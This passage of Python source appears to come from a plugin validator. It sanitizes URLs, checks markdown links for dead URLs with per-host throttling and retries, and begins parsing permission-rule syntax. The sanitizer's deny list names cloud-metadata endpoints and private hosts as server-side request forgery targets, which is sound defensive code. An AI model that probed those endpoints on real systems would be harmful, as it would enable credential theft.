    if not url.startswith(("http://", "https://")):
        return None

    try:
        parsed = urlparse(url)
    except Exception:
        return None

    # Must have a valid hostname
    if not parsed.hostname:
        return None

    host = parsed.hostname.lower()

    # Block private/internal IPs and localhost variants
    unsafe_hosts = {
        "localhost",
        "127.0.0.1",
        "0.0.0.0",
        "::1",
        "[::1]",
        "169.254.169.254",  # AWS metadata endpoint
        "metadata.google.internal",  # GCP metadata
    }
    if host in unsafe_hosts:
        return None

    # Block private IP ranges (10.x, 172.16-31.x, 192.168.x)
    import ipaddress

    try:
        ip = ipaddress.ip_address(host)
        if ip.is_private or ip.is_loopback or ip.is_link_local or ip.is_reserved:
            return None
    except ValueError:
        pass  # Not an IP address — hostname is fine

    # Block URLs with credentials (user:pass@host)
    if parsed.username or parsed.password:
        return None

    # Block non-standard ports commonly used for internal services
    if parsed.port and parsed.port not in (80, 443, 8080, 8443):
        return None

    # Strip fragments — they're client-side only
    # Rebuild URL without fragment to avoid injection in fragment
    clean = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
    if parsed.query:
        # Only allow simple query params (no nested URLs or shell chars)
        safe_query = re.sub(r"[;&|`$(){}]", "", parsed.query)
        if safe_query:
            clean += f"?{safe_query}"

    # Length limit — URLs over 2048 chars are suspicious
    if len(clean) > 2048:
        return None

    return clean


#: HTTP status codes that may clear up on retry (transient upstream state).
#  Used by validate_md_urls() to distinguish real dead URLs from flaky ones.
#  408=Request Timeout, 425=Too Early, 429=Too Many Requests,
#  500=Internal Server Error, 502=Bad Gateway, 503=Service Unavailable,
#  504=Gateway Timeout.
_TRANSIENT_HTTP_CODES: frozenset[int] = frozenset({408, 425, 429, 500, 502, 503, 504})

#: Hosts that aggressively throttle anonymous HEAD requests from one IP.
#  github.com SYN-resets parallel HEADs when several arrive simultaneously,
#  producing the false-positive "Dead URL (unreachable)" reported in issues
#  #12 and #13. Cap per-host concurrency to 2 to avoid the reset.
_STRICT_HOST_CONCURRENCY: dict[str, int] = {
    "github.com": 2,
    "www.github.com": 2,
    "api.github.com": 2,
    "raw.githubusercontent.com": 2,
    "gist.github.com": 2,
    "codeload.github.com": 2,
}

#: Default per-host cap for hosts not listed in _STRICT_HOST_CONCURRENCY.
#  Still prevents a single upstream from seeing 16 parallel HEADs.
_DEFAULT_PER_HOST_CONCURRENCY: int = 4

#: Per-host transient-error retry budget. github.com sometimes returns
#  socket timeouts under burst load even when the URL is healthy; bumping
#  the retry budget for github-family hosts mirrors the spirit of the
#  github-timeouts rule (be patient with transient failures) without
#  bloating the runtime of `--strict` scans of arbitrary external URLs.
#
#  Counts are EXTRA attempts beyond the function's `max_retries` param —
#  so an entry of 2 means github.com gets +2 attempts compared to the
#  default. Total cap: max_retries + extra + 1 attempts.
_HOST_TRANSIENT_RETRY_BONUS: dict[str, int] = {
    "github.com": 2,
    "www.github.com": 2,
    "api.github.com": 2,
    "raw.githubusercontent.com": 2,
    "gist.github.com": 2,
    "codeload.github.com": 2,
    "objects.githubusercontent.com": 2,
}

#: Per-host linear-backoff multiplier (seconds added per retry attempt) —
#  longer than the default 0.4 so github.com doesn't get hammered while
#  it's actively rate-limiting us.
_HOST_RETRY_BACKOFF: dict[str, float] = {
    "github.com": 1.5,
    "www.github.com": 1.5,
    "api.github.com": 1.5,
    "raw.githubusercontent.com": 1.5,
    "gist.github.com": 1.5,
    "codeload.github.com": 1.5,
    "objects.githubusercontent.com": 1.5,
}


def _is_transient_url_error(exc: BaseException | None) -> bool:
    """True if `exc` is a network error that may clear up on retry.

    Covers: socket/TimeoutError, ssl.SSLError, connection resets,
    http.client.RemoteDisconnected/BadStatusLine, and URLError that
    wraps any of the above. Permanent errors (DNS NXDOMAIN,
    ConnectionRefused to a dead host) return False.
    """
    if exc is None:
        return False

    import socket
    import ssl
    import urllib.error
    from http.client import BadStatusLine, RemoteDisconnected

    if isinstance(exc, (socket.timeout, TimeoutError)):
        return True
    if isinstance(exc, ssl.SSLError):
        return True
    if isinstance(exc, (RemoteDisconnected, BadStatusLine)):
        return True
    if isinstance(exc, ConnectionResetError):
        return True
    if isinstance(exc, urllib.error.HTTPError):
        return exc.code in _TRANSIENT_HTTP_CODES
    if isinstance(exc, urllib.error.URLError):
        # Peek at the wrapped reason — that's where the actionable info lives.
        return _is_transient_url_error(getattr(exc, "reason", None))
    return False


def _format_url_exception(exc: BaseException | None) -> str:
    """Render a short, filesystem-safe one-line summary of `exc` for a WARNING.

    Keeps the exception type name and (when helpful) the wrapped reason
    type or a trimmed str(e). Avoids dumping stack traces into reports.
    """
    if exc is None:
        return "unreachable"

    import urllib.error

    name = type(exc).__name__
    if isinstance(exc, urllib.error.URLError):
        reason = getattr(exc, "reason", None)
        if reason is not None and not isinstance(reason, str):
            return f"{name}: {type(reason).__name__}"
        if isinstance(reason, str) and reason:
            return f"{name}: {reason[:80]}"
        return name

    msg = str(exc)
    if msg and len(msg) <= 80:
        return f"{name}: {msg}"
    return name


#: Issue #119 — apt/dnf/yum package-REPOSITORY BASE URLs are not webpages and
#  legitimately 404 on a direct GET (the package manager fetches sub-paths like
#  `<base>/dists/stable/Release` or `<base>/repodata/repomd.xml`, never `<base>`
#  itself). Flagging them as "Dead URL" is a structural false positive: the
#  install recipe is correct. These line patterns recognise the standard repo
#  source declarations so the URL tokens on them can be skipped. (Plain Python
#  `re`, not the re2 skillaudit catalog — lookaround is unused regardless.)
#  - apt:  `deb [opts] <base> suite component...`  /  `deb-src <base> ...`
#  - dnf/yum: `baseurl=<base>` / `mirrorlist=<base>` / `metalink=<base>` inside a `.repo`
#  - dnf cmd: `dnf config-manager --add-repo <base-or-.repo>` / `yum-config-manager --add-repo ...`
_APT_SOURCE_LINE_RE = re.compile(r"^\s*deb(?:-src)?\b", re.IGNORECASE)
_DNF_REPO_KEY_RE = re.compile(r"^\s*(?:baseurl|mirrorlist|metalink)\s*=", re.IGNORECASE)
_DNF_ADD_REPO_RE = re.compile(r"\b(?:dnf|yum)-?\s*config-manager\b.*?--add-repo\b", re.IGNORECASE)
#: A bare URL token (no markdown / quoting noise) used to pull the repo base out
#  of a recognised source line.
_BARE_URL_TOKEN_RE = re.compile(r"https?://[^\s\)\]\"'<>`]+")


def _collect_package_repo_urls(content: str) -> set[str]:
    """Return the set of URL tokens that sit on an apt/dnf package-repo source line.

    Issue #119: a URL extracted from a `deb …` apt source line or a dnf/yum
    `baseurl=`/`--add-repo …` declaration is a package-repository BASE, not a
    link — it 404s by design. We scan the ORIGINAL content (not the
    fence-stripped copy) line-by-line because these declarations appear in bare
    prose, indented code blocks, AND fenced blocks, and the dead-link checker
    extracts from the non-fenced text. Only the URL tokens ON such lines are
    collected, so a genuinely-dead link elsewhere in ordinary prose is untouched.

    Trailing punctuation is normalised to match how `validate_md_urls` strips
    extracted URLs (`.rstrip(".,;:!?)`")`), so a collected base lines up with the
    extracted token regardless of trailing characters.
    """
    repo_urls: set[str] = set()
    for line in content.splitlines():
        is_repo_line = bool(
            _APT_SOURCE_LINE_RE.match(line) or _DNF_REPO_KEY_RE.match(line) or _DNF_ADD_REPO_RE.search(line)
        )
        if not is_repo_line:
            continue
        for m in _BARE_URL_TOKEN_RE.finditer(line):
            repo_urls.add(m.group(0).rstrip(".,;:!?)`"))
    return repo_urls


# Aggregate wall-clock ceiling for the WHOLE dead-link phase (issue #180).
#
# Every individual request is already bounded (`timeout`, 8s) and retried a
# bounded number of times — but their SUM is not. `validate_md_urls` is called
# ONCE PER MARKDOWN FILE, and the per-host semaphores below are scoped to a
# single call, so the throttling that would pace a burst resets on every file
# and the phase grows with (files x URLs). On a cold CI runner against a host
# that is slow or rate-limiting anonymous requests, a field report measured this
# phase running to the validate job's own 25-30 min cap while producing no
# output at all (#180). That is the same "bounded per item, unbounded in
# aggregate" defect issue #162 fixed for REPO LINT — it was simply still open
# for this phase.
#
# A dead link is a WARNING, and WARNING never blocks (not even under --strict),
# so a budget-forced skip cannot weaken any gate: the worst case is that a dead
# link goes unreported for one run, which is strictly better than the validator
# being killed before it reports anything at all.
_URL_CHECK_PHASE_TIMEOUT_ENV = "PLUGIN_URL_CHECK_PHASE_TIMEOUT"
# 300s: comfortably above a healthy full run, and well under the 25-30 min
# validate-job ceiling, so it cannot false-skip a healthy slow run yet always
# fires long before the job itself is killed.
_DEFAULT_URL_CHECK_PHASE_TIMEOUT = 300.0

# Returned in the suffix slot when the budget expired before a URL was tried.
# Contains a NUL so no genuine warning suffix can ever collide with it.
_URL_CHECK_SKIPPED = "\x00cpv-url-check-skipped"


def url_check_phase_timeout() -> float:
    """Resolve the aggregate wall-clock budget for the whole dead-link phase.

    Returns ``PLUGIN_URL_CHECK_PHASE_TIMEOUT`` (seconds) when it is set to a
    positive number, else the default. An empty, zero, negative, or unparseable
    value falls back to the default — mirroring ``_phase_timeout`` in the lint
    engine, so a typo can never DISABLE the guard or set a near-zero ceiling
    that would skip every URL.
    """
    raw = os.environ.get(_URL_CHECK_PHASE_TIMEOUT_ENV, "").strip()
    if not raw:
        return _DEFAULT_URL_CHECK_PHASE_TIMEOUT
    try:
        override = float(raw)
    except ValueError:
        return _DEFAULT_URL_CHECK_PHASE_TIMEOUT
    return override if override > 0 else _DEFAULT_URL_CHECK_PHASE_TIMEOUT


# ---------------------------------------------------------------------------
# Per-phase progress markers (issue #180)
# ---------------------------------------------------------------------------
# A validate step that is killed at its job timeout leaves a log that says
# nothing about WHICH phase was in flight, so triage starts from zero. The
# `tee` (v3.22.0) preserves whatever was emitted, but the validator emitted
# almost nothing until its final report — so there was nothing to preserve.
#
# These markers close that: every phase announces START before it runs and
# DONE with its elapsed time after. A killed run therefore ends with one or
# more STARTs that never got a DONE, and those are exactly the stuck phases.
#
# Deliberately ON BY DEFAULT. The whole value is being there for the hang you
# did NOT predict; an opt-in flag is useless in exactly that case. Set
# PLUGIN_PROGRESS=0 to silence.
#
# STDERR ONLY, always: the --json contract is that stdout carries the JSON
# object and nothing else, so a consumer can json.loads() the whole buffer.
_PROGRESS_ENV = "PLUGIN_PROGRESS"
_PROGRESS_PREFIX = "[cpv-phase]"
# ASCII only — these land in Windows consoles and CI logs of every encoding.
_PROGRESS_OFF = frozenset({"0", "false", "no", "off"})


def phase_progress_enabled() -> bool:
    """True unless ``PLUGIN_PROGRESS`` is set to a falsy value."""
    return os.environ.get(_PROGRESS_ENV, "").strip().lower() not in _PROGRESS_OFF


def _emit(text: str) -> None:
    """Write one progress line, or give up silently.

    A progress marker is DIAGNOSTICS, never a gate, so it must not be able to
    fail a validation. Two ways stderr can refuse a write, both reachable in
    ordinary use and both verified to raise:

    * ``BrokenPipeError`` (an OSError) — ``cpv-remote-validate … 2>&1 | head``
      closes the pipe once head has its lines. This became likely the moment
      we started emitting ~90 lines instead of almost none.
    * ``ValueError`` — stderr already closed by an embedding process.

    Swallowing is the right call HERE and nowhere else: the alternative is a
    run that fails because nobody was reading its log.
    """
    try:
        print(text, file=sys.stderr, flush=True)
    except (OSError, ValueError):
        pass


def emit_phase_start(name: str) -> None:
    """Announce that phase ``name`` is about to run."""
    # Register BEFORE the progress-enabled check, and outside it: the watchdog
    # names the stuck phase in its abort diagnostic (#190), and that has to work
    # for the operator who ran with PLUGIN_PROGRESS=0 — which is precisely the
    # run whose hang is otherwise unattributable.
    from cpv_watchdog import note_phase_start  # noqa: PLC0415

    note_phase_start(name)
    if phase_progress_enabled():
        _emit(f"{_PROGRESS_PREFIX} START {name}")


def emit_phase_done(name: str, elapsed: float) -> None:
    """Announce that phase ``name`` finished, with its wall-clock cost."""
    from cpv_watchdog import note_phase_done  # noqa: PLC0415

    note_phase_done(name)
    if phase_progress_enabled():
        _emit(f"{_PROGRESS_PREFIX} DONE  {name} {elapsed:.1f}s")


def validate_md_urls(
    md_file: Path,
    plugin_root: Path,
    report: ValidationReport,
    *,
    timeout: float = 8.0,
    skip_domains: set[str] | None = None,
    url_cache: dict[str, bool] | None = None,
    max_retries: int = 2,
    retry_backoff: float = 0.4,
    deadline: float | None = None,
    skipped: list[str] | None = None,
) -> None:
    """Validate that URLs referenced in a markdown file are reachable.

    Extracts URLs from markdown links [text](url) and bare URLs in text.
    Does HTTP HEAD requests with timeout. Reports dead URLs as WARNING.

    Uses a cache dict (shared across calls) to avoid re-checking the same URL.
    All URLs are sanitized before any network request is made.

    Reachability strategy (issues #12, #13 — GitHub false-positive fix):

    1. **Per-host concurrency cap**: github.com and its sibling hosts rate-limit
       parallel anonymous HEAD requests from a single IP. Each host gets a
       semaphore (cap 2 for strict hosts, 4 otherwise) so concurrent HEADs
       against the same upstream never exceed the safe ceiling.
    2. **Retry on transient**: network timeouts, SSL handshake failures,
       RemoteDisconnected, and 429/503 HTTP codes are retried up to
       `max_retries` times with linear backoff (`retry_backoff` seconds
       per attempt). A genuinely dead URL stays dead across all retries.
    3. **HEAD → GET fallback**: the first retry uses GET instead of HEAD.
       Some CDNs (and occasionally GitHub) silently drop HEAD requests but
       serve GET cleanly.
    4. **Exception surfacing**: the WARNING now includes the exception type
       (and wrapped reason, when present) so users can distinguish a real
       DNS failure from a transient `socket.timeout`.
    5. **Env opt-out**: setting `CPV_SKIP_URL_CHECK=1` short-circuits the
       function — useful for air-gapped networks and release pipelines
       that treat WARNINGs as blocking.
    """
    import os
    import ssl
    import threading
    import time
    import urllib.error
    import urllib.request
    from concurrent.futures import ThreadPoolExecutor
    from urllib.parse import urlparse

    # Escape hatch for air-gapped environments and CI/CD pipelines that
    # can't afford false-positive WARNINGs. See issues #12, #13.
    if os.environ.get("CPV_SKIP_URL_CHECK") in ("1", "true", "yes", "on"):
        return

    try:
        content = md_file.read_text(encoding="utf-8")
    except Exception:
        return

    # Fresh-scaffold special case: when validating a brand-new plugin that
    # has not yet been pushed to GitHub (no `.git/` dir AND no `origin`
    # remote), the plugin's OWN homepage/repository URLs are guaranteed
    # to 404 until the first push. Adding them to skip_domains here keeps
    # the slurp/scaffold workflow noise-free without weakening dead-URL
    # checks for shipped plugins.
    own_urls_to_skip: set[str] = set()
    git_dir = plugin_root / ".git"
    if not git_dir.exists():
        plugin_json = plugin_root / ".claude-plugin" / "plugin.json"
        if plugin_json.is_file():
            try:
                manifest = json.loads(plugin_json.read_text(encoding="utf-8"))
                for key in ("homepage", "repository"):
                    val = manifest.get(key)
                    if isinstance(val, str) and val.startswith(("http://", "https://")):
                        # Strip trailing slash for matching
                        own_urls_to_skip.add(val.rstrip("/"))
            except (OSError, json.JSONDecodeError):
                pass

    if skip_domains is None:
        # Domains to skip: localhost, example domains, local IPs, placeholders
        skip_domains = {
            "localhost",
            "127.0.0.1",
            "0.0.0.0",
            "example.com",
            "example.org",
            "example.net",
            "evil.com",
            "attacker.com",
            "malicious.com",  # Security documentation examples
            "placeholder",
            "your-",
        }

    if url_cache is None:
        url_cache = {}

    rel_md = str(md_file.relative_to(plugin_root)) if md_file.is_relative_to(plugin_root) else md_file.name

    # Issue #119 — collect apt/dnf package-repository BASE URLs (e.g. the
    # `https://cli.github.com/packages` token on a `deb … stable main` line).
    # These are repo bases, not links — they 404 by design — so they must not be
    # flagged as dead. Computed from the ORIGINAL content (the bare/indented
    # source lines that survive fence-stripping are exactly where these appear).
    package_repo_urls = _collect_package_repo_urls(content)

    # Strip fenced code blocks — URLs in code examples shouldn't be validated
    content_no_codeblocks = re.sub(r"```[\s\S]*?```", "", content)

    # Extract URLs from markdown links AND bare URLs.
    # NOTE: backtick (`) is in the stop-set so URLs wrapped in inline code
    # like `` `https://example.com/path` `` capture cleanly without dragging
    # the closing backtick + adjacent punctuation into the match. Without
    # this, the input "Do not include `https://github.com/`," produced a
    # URL of "https://github.com/`," which the trailing-punctuation strip
    # reduced to bare "https://github.com/" — a meaningless homepage probe
    # that occasionally rate-limits and surfaced as a false-positive
    # "Dead URL" WARNING (issue: dead-URL false-positives, 2026-05-09).
    url_re = re.compile(r"https?://[^\s\)\]\"'<>`]+")

    # Create SSL context once, outside the loop.
    # NOTE: certificate verification is ON (default context, nothing relaxed).
    # A certificate verification failure is not a dead link: the host answered
    # the handshake, so `_check_one` below treats it as reachable and reports
    # nothing.
    ctx = ssl.create_default_context()

    checked_urls: set[str] = set()

    # Two-phase scan (v2.26.0 — URL checks are now parallelized).
    #
    # Before v2.26.0 the loop ran one HEAD request at a time with an 8s
    # timeout, so a file with N unreachable URLs spent ~8N seconds in
    # IO wait. This dominated `validate_plugin.py --strict` runtime on
    # any plugin that referenced a few dead or slow links.
    #
    # Phase 1 — collect the (raw_url, safe_url) pairs we actually need
    # to hit the network for, plus any cache-hit results we can report
    # immediately. Phase 2 — dispatch the remainder to a thread pool
    # and drain results.
    to_check: list[tuple[str, str]] = []  # (raw_url, safe_url)

    for match in url_re.finditer(content_no_codeblocks):
        raw_url = match.group(0).rstrip(".,;:!?)`")  # Strip trailing punctuation and backticks

        # Issue #119: skip apt/dnf package-repository BASE URLs — they are not
        # webpages and 404 by design (the package manager fetches `<base>/dists/…`
        # / `<base>/repodata/…`, never `<base>`). Genuinely-dead links in ordinary
        # prose/markdown are unaffected (only URLs on a recognised repo source
        # line are in this set).
        if raw_url in package_repo_urls:
            continue

        if raw_url in checked_urls:
            continue
        checked_urls.add(raw_url)

        # Skip malformed/truncated URLs (bare protocol, too short to be real)
        if len(raw_url) < 12 or raw_url in ("http://", "https://", "http://`", "https://`"):
            continue
        # Skip template URLs with placeholders, generic owner/repo patterns, and ellipsis
        if re.search(
            r"[{}<>]|\$\w|placeholder|your-|example\.com|/owner/|/OWNER/|/user/|/USER/|\.\.\.", raw_url, re.IGNORECASE
        ):
            continue

        # Skip known-skippable domains before sanitization
        try:
            parsed = urlparse(raw_url)
            host = parsed.hostname or ""
            if any(skip in host for skip in skip_domains):
                continue
            # Skip bare-host URLs (path empty or "/" — i.e. just the
            # homepage). These are usually parser artefacts ("see github.com")
            # not real link checks, AND popular hosts (github.com, gitlab.com)
            # rate-limit homepage HEADs aggressively, producing false-positive
            # "Dead URL: https://github.com/" WARNINGs in CPV's own self-scan
            # that confuse newcomers. A genuine link to a homepage will still
            # resolve at scaffold time when a writer expands a placeholder.
            if parsed.path in ("", "/"):
                continue
        except Exception:
            continue

        # Skip the plugin's own homepage/repository URLs when no .git/ exists
        # yet (fresh scaffold — URLs would 404 until first push).
        if own_urls_to_skip:
            stripped = raw_url.rstrip("/")
            if any(stripped == own or stripped.startswith(own + "/") for own in own_urls_to_skip):
                continue

        # Sanitize URL before any network request
        safe_url = _sanitize_url(raw_url)
        if safe_url is None:
            continue  # Silently skip unsafe URLs (internal IPs, credentials, etc.)

        # Cache hit — report immediately, skip the network
        if safe_url in url_cache:
            if not url_cache[safe_url]:
                report.warning(f"Dead URL: {raw_url} in {rel_md}", rel_md)
            continue

        to_check.append((raw_url, safe_url))

    if not to_check:
        return

    # Per-host semaphores. Scoped to this call so each validate_md_urls()
    # invocation is isolated — no surprise throttling carried between
    # markdown files or plugin runs. The cache is keyed by hostname so
    # all URLs against the same host share a single semaphore.
    sem_cache: dict[str, threading.Semaphore] = {}
    sem_cache_lock = threading.Lock()

    def _sem_for(host: str) -> threading.Semaphore:
        with sem_cache_lock:
            sem = sem_cache.get(host)
            if sem is None:
                cap = _STRICT_HOST_CONCURRENCY.get(host, _DEFAULT_PER_HOST_CONCURRENCY)
                sem = threading.Semaphore(cap)
                sem_cache[host] = sem
            return sem

    def _one_request(url: str, method: str) -> tuple[int | None, BaseException | None]:
        """Single HEAD/GET. Returns (status_code, exc).

        Exactly one of status_code / exc is non-None.
        - HTTPError becomes (code, None) since GitHub-style 401/403/405
          carry useful information — we don't need the exception object.
        - Other exceptions (timeouts, connection resets, etc.) become
          (None, exc) so the caller can decide whether to retry.
        """
        try:
            req = urllib.request.Request(url, method=method)
            # Issue #16 category G: Google Fonts (and a few other CDNs)
            # gate by User-Agent; an obviously-bot UA gets HTTP 400 even
            # when the resource exists. A full browser-shaped UA gets 200.
            # We intentionally identify as a real Chrome to maximise
            # compatibility while keeping an "AppleWebKit/CPV-link" trail
            # in server logs for sysadmins who want to filter our traffic.
            req.add_header(
                "User-Agent",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
                "AppleWebKit/537.36 (KHTML, like Gecko) "
                "Chrome/121.0.0.0 Safari/537.36 CPV-LinkChecker/1.0",
            )
            req.add_header(
                "Accept",
                "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            )
            req.add_header("Accept-Language", "en-US,en;q=0.5")
            with urllib.request.urlopen(req, timeout=timeout, context=ctx) as resp:
                return (resp.status, None)
        except urllib.error.HTTPError as e:
            return (e.code, None)
        except BaseException as e:  # noqa: BLE001 — return exception to caller
            return (None, e)

    def _check_one(pair: tuple[str, str]) -> tuple[str, str, bool, str | None]:
        """Returns (raw_url, safe_url, is_alive, warning_suffix_or_None).

        Retry loop: up to `max_retries + bonus + 1` attempts total. First
        attempt uses HEAD; subsequent attempts use GET (HEAD-drop-on-CDN
        fallback). Only transient errors (_is_transient_url_error /
        _TRANSIENT_HTTP_CODES) trigger retry — a confirmed 404 returns
        immediately.

        Per-host retry budget bumped via `_HOST_TRANSIENT_RETRY_BONUS` so
        github.com (the host most likely to throttle anonymous HEADs)
        gets extra patience without slowing scans of arbitrary URLs.
        """
        raw_url, safe_url = pair

        # Budget exhausted: do not start another request. Reported as SKIPPED,
        # never as dead — we did not check it, and inventing a dead-link
        # warning for a URL nobody contacted would be worse than the silence
        # this budget exists to prevent.
        if deadline is not None and time.monotonic() >= deadline:
            return (raw_url, safe_url, True, _URL_CHECK_SKIPPED)

        host = (urlparse(safe_url).hostname or "").lower()
        sem = _sem_for(host)

        last_suffix = "unreachable"

        # Per-host retry tuning (github-timeouts-rule semantics).
        host_attempts = max_retries + _HOST_TRANSIENT_RETRY_BONUS.get(host, 0)
        host_backoff = _HOST_RETRY_BACKOFF.get(host, retry_backoff)
        backoff_cap = max(1.5, host_backoff * 4)

        for attempt in range(host_attempts + 1):
            if attempt > 0:
                # Linear backoff — capped so no single dead URL stretches
                # `--strict` runtime past a sane upper bound.
                time.sleep(min(backoff_cap, host_backoff * attempt))

            # Re-check the budget per attempt, not only at task entry.
            # The entry check gates task START; everything after it — the
            # retry ladder and the per-host semaphore queue — could still
            # run long past the deadline. Worst case on a fully-timing-out
            # strict host was ~55s per URL (5 attempts x 8s + backoff) with
            # up to 16 started tasks draining 2-at-a-time, so the 300s phase
            # budget could overshoot by minutes. A retry is a NEW request, so
            # declining to start one is the same decision the entry check
            # makes. First attempt is exempt: a task admitted under the
            # budget always gets one real request, or a URL could be reported
            # SKIPPED having never been tried even once.
            if attempt > 0 and deadline is not None and time.monotonic() >= deadline:
                return (raw_url, safe_url, True, _URL_CHECK_SKIPPED)

            with sem:
                # Re-check after ACQUIRING the semaphore too: on a strict host
                # (concurrency 2) a task can sit in this queue for a long time,
                # and the budget may have expired while it waited.
                if deadline is not None and time.monotonic() >= deadline:
                    return (raw_url, safe_url, True, _URL_CHECK_SKIPPED)

                # First attempt: HEAD (cheap). On retry, switch to GET
                # because some CDNs (and occasionally GitHub) drop HEAD.
                method = "HEAD" if attempt == 0 else "GET"
                code, exc = _one_request(safe_url, method)

                # Classic 405 Method Not Allowed → always GET.
                if code == 405:
                    code, exc = _one_request(safe_url, "GET")

            # Evaluate outside semaphore so the retry sleep doesn't hold it.
            if code is not None:
                if code in (401, 403):
                    # Auth-protected — the URL exists, just not anonymously readable.
                    return (raw_url, safe_url, True, None)
                if code < 400:
                    return (raw_url, safe_url, True, None)
                # Error status. Retry if transient; otherwise it's dead.
                last_suffix = f"HTTP {code}"
                if code not in _TRANSIENT_HTTP_CODES or attempt >= host_attempts:
                    return (raw_url, safe_url, False, last_suffix)
                # Transient → fall through to retry.
                continue

            # Certificate verification failure: TLS verification is on, so a bad
            # certificate surfaces here as an exception, not as a status code.
            # This is a liveness probe and the host answered the handshake, so
            # treat the URL as reachable and report nothing.
            if isinstance(exc, ssl.SSLCertVerificationError) or isinstance(
                getattr(exc, "reason", None), ssl.SSLCertVerificationError
            ):
                return (raw_url, safe_url, True, None)

            # Network-level exception. Surface the type so users can tell
            # a DNS failure from a socket.timeout.
            last_suffix = f"unreachable: {_format_url_exception(exc)}"
            if not _is_transient_url_error(exc) or attempt >= host_attempts:
                return (raw_url, safe_url, False, last_suffix)
            # Transient → fall through to retry.

        return (raw_url, safe_url, False, last_suffix)

    # Bounded worker pool: each worker may block up to `timeout` seconds on
    # a slow URL, so wall-clock time is approximately
    #   ceil(len(to_check) / max_workers) * worst-case-timeout
    # 16 workers is a comfortable pool size; the per-host semaphores above
    # prevent any single upstream from seeing all 16 at once.
    max_workers = min(16, max(1, len(to_check)))
    with ThreadPoolExecutor(max_workers=max_workers) as pool:
        for raw_url, safe_url, is_alive, suffix in pool.map(_check_one, to_check):
            if suffix == _URL_CHECK_SKIPPED:
                # Deliberately NOT cached: it was never contacted, so recording
                # it as alive would let a later file trust a check that never ran.
                if skipped is not None:
                    skipped.append(raw_url)
                continue
            url_cache[safe_url] = is_alive
            if not is_alive:
                label = f"Dead URL ({suffix})" if suffix else "Dead URL"
                report.warning(f"{label}: {raw_url} in {rel_md}", rel_md)


@dataclass
class MarketplaceContext:
    """Shared, once-built context for the dependency-graph validator (TRDD-747d7bbc).

    A single instance is built once per marketplace scan and reused across
    every per-plugin dependency validation — identical to how
    ``marketplace_resolver`` caches in ``validate_marketplace.py``.

    ``plugins`` maps plugin name -> ``cpv_dependency_graph.PluginNode``.
    ``allowlist`` is the cross-marketplace dependency allowlist (TRDD-20108ab7)
    — an opaque set of plugin names this bundle explicitly permits depending
    on even though they live outside it. Empty until that TRDD ships; this
    validator degrades to MAJOR-with-warning for any extra-marketplace edge
    until then (§5.7 of TRDD-747d7bbc).
    """

    plugins: dict = field(default_factory=dict)
    allowlist: set = field(default_factory=set)
    scope: str = "marketplace"


# =============================================================================
# Permission-rule syntax (CC v2.1.260 spec sync, TRDD reports/cc-spec-sync-2260)
# =============================================================================
#
# CPV historically value-checked ONLY `permissions.defaultMode` — the
# individual rule STRINGS inside `permissions.{allow,ask,deny}` were never
# parsed. Claude Code v2.1.260 changed 5 permission-rule-syntax behaviors
# (see the audit report cited above); this section implements the 3
# actionable ones as a single shared checker so both `validate_project_scope`
# and `validate_local_scope` get identical detection without duplicating the
# parsing logic (or the tool-name alternation, imported below).

_PATH_SPECIFIER_TOOLS = frozenset({"Read", "Edit", "Write", "MultiEdit", "Glob"})

# A Windows drive-letter path prefix (`C:\...`). A rule string reaching this
# point has already had its `<Tool>(` prefix stripped, so the specifier
# itself starts with the drive letter when present.
_WINDOWS_DRIVE_SPECIFIER_RE = re.compile(r"^[A-Za-z]:\\")


def _permission_rule_tool_names() -> tuple[str, ...]:
    """The Claude Code tool-name alternation used to recognize a well-formed
    permission-rule prefix (``<ToolName>(``).

    Imported from ``_skillaudit_json_context._TOOL_NAMES_FOR_GLOB_RE`` — the
    audit report's explicit instruction is to REUSE that alternation rather
    than duplicate it, since a second hand-typed tool list drifts stale the
    moment Claude Code adds a tool (exactly what happened before that list
    was derived from ``CANONICAL_TOOLS | TOOL_ALIASES``).
    """
    from _skillaudit_json_context import (
        _TOOL_NAMES_FOR_GLOB_RE,  # type: ignore[import-not-found]
    )

    return _TOOL_NAMES_FOR_GLOB_RE


def _match_permission_rule_tool(value: str) -> str | None:
    """Return the tool name iff ``value`` starts with ``<ToolName>(``."""
    for name in _permission_rule_tool_names():  # already sorted longest-first
        if value.startswith(name + "("):
            return name
    return None


def _extract_permission_rule_specifier(value: str, tool: str) -> tuple[str, str] | None:
    """Split ``value`` into ``(specifier, trailing)`` after the ``<tool>(``
    prefix, matching parentheses by DEPTH rather than stopping at the first
    ``)`` — a naive ``[^)]*``-style match mis-splits a specifier that itself
    contains balanced parentheses, e.g. ``Edit(./src/(gen)/**)``.

    Returns ``None`` when the parentheses never balance (unparseable — no
    finding is safer than a fabricated one).
    """
    rest = value[len(tool) + 1 :]  # text after the opening "("
    depth = 1
    for idx, ch in enumerate(rest):
        if ch == "(":
            depth += 1
        elif ch == ")":
            depth -= 1
            if depth == 0:
                return rest[:idx], rest[idx + 1 :]
    return None


def _has_unclosed_bracket(specifier: str) -> bool:
    """True iff ``specifier`` has an opening ``[`` with no matching ``]``.

    Pre-Claude-Code-v2.1.260 an uncompilable glob (e.g. an unclosed ``[``)
    made EVERY file edit fail with ``Invalid regular expression``; the rule
    now silently narrows to guarding only its literal path instead — the
    author never learns their glob doesn't do what they meant.
    """
    depth = 0
    for ch in specifier:
        if ch == "[":
            depth += 1
        elif ch == "]" and depth > 0:
            depth -= 1
    return depth > 0


def _has_wildcard_before_subcommand(specifier: str) -> bool:
    """True iff a bare ``*`` token appears before the rest of the command.

    ``Bash(git * main)`` also matches any options inserted at that position
    and approves them without a prompt (errors.md) — Claude Code emits its
    own startup warning for this shape. A TRAILING ``*`` (``git commit *``)
    is the normal "match anything after this point" idiom and is not flagged.
    """
    tokens = specifier.split()
    for idx, token in enumerate(tokens):
        if token == "*" and idx < len(tokens) - 1:
            return True
    return False


def _rule_has_windows_escaped_paren(specifier: str) -> bool:
    """True iff ``specifier`` is a Windows drive path containing a literal
    ``\\(`` or ``\\)`` — read as an escaped parenthesis rather than a path
    separator (``Edit(C:\\dir\\(name)\\**)``).
    """
    return bool(_WINDOWS_DRIVE_SPECIFIER_RE.match(specifier)) and ("\\(" in specifier or "\\)" in specifier)


def check_permission_rule_syntax(value: object) -> list[tuple[str, str]]:
    """Check one ``permissions.{allow,ask,deny}[]`` rule string against the
    Claude Code v2.1.260 permission-rule-syntax fixes.

    Returns a list of ``(severity, message)`` pairs — ``severity`` is one of
    ``"major"`` / ``"warning"`` / ``"info"``, matching a ``ValidationReport``
